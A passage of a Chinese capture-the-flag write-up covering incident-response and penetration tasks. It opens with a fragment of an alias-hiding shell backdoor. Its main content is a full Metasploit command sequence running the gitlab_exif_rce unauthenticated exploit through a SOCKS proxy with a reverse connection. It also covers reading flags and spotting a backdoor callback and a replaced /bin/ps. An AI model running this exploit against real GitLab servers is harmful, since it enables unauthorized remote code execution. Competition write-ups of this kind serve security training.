'alerts(){ alias "$@" | grep -v unalias | sed "s/alerts.*lambda.*/ls --color=auto'
\'
'/";};alerts'
```

答案为 43.24.192.251:9999

### 综合渗透 3

顺带 cat /flag 出综合渗透 3 的 flag

## Gitlab

### 应急响应 5

找 GitLab 后门中回连的IP地址及端口号

找 GitLab 后门中回连的IP地址及端口号

这题队友先到内网里面去用 FRP 把内网穿透出来到我们比赛内网了，给我开了一个 socks5 的代理 socks5://10.50.119.22:7007

还是去 msf 里面搜索一下 gitlab，能搜出来很多，但是能用来 rce 的很少，有这样一个 CVE 被我抓住了（其实是不断试错试到了这个）

而且这个 exploit 的描述里面有 GitLab Unauthenticated ，很符合我们登陆不进去的情况

```
msf
 exploit
 >
 search
 gitlab

 8
 exploit/multi/http/gitlab_exif_rce
 2021-04-14
 excellent
 Yes
 GitLab
 Unauthenticated
 Remote
 ExifTool
 Command
 Injection

 9
 \_
 target:
 Unix
 Command
 .
 .
 .
 .

 10
 \_
 target:
 Linux
 Dropper
```

那还说啥，直接用呗，先配置一条龙

```
msf
 >
 use
 9

msf
 exploit
(
multi/http/gitlab_exif_rce
) 
>
 set
 RHOSTS
 192.168.190.20

RHOSTS
 =
>
 192.168.190.20

msf
 exploit
(
multi/http/gitlab_exif_rce
) 
>
 set
 RPORT
 8000

RPORT
 =
>
 8000

msf
 exploit
(
multi/http/gitlab_exif_rce
) 
>
 set
 LHOST
 YOUR_IP

LHOST
 =
>
 YOUR_IP

msf
 exploit
(
multi/http/gitlab_exif_rce
)
>
 set
 Proxies
 socks5://10.50.119.22:7007

Proxies
 =
>
 socks5://10.50.119.22:7007

msf
 exploit
(
multi/http/gitlab_exif_rce
) 
>
 set
 ReverseAllowProxy
 true

ReverseAllowProxy
 =
>
 true

msf
 exploit
(
multi/http/gitlab_exif_rce
) 
>
 run
```

然后就跑通了

这题出来纯属误打误撞，原来的题目说是要找到木马文件逆向的，但是我看 netstat 了

```
$
 netstat
 -ano
```

发现建立了很多与 10.3.4.66:12615 的连接，所以就交了，结果就对了 =-=

### 综合渗透 4

依旧是 cat /flag

### 应急响应 4（赛后出）

这题要找被黑客替换掉的程序

这题要找被黑客替换掉的程序

赛后跟别人讨论的时候出的

在找马的时候，我习惯性用 ps 的，结果 ps 只有 bash 这一个结果，而且我用 msf 获取的恰好是 bash，我以为是权限不够还是咋滴，写了个替代方案去读 /proc/cmdline ，结果没想到被我认为是障眼法的 ps 是最终答案 => /bin/ps ，血亏 300 分（虽然交了也没有二等奖）

# FIN

## Comments

留下你的见解与看法吧🎉
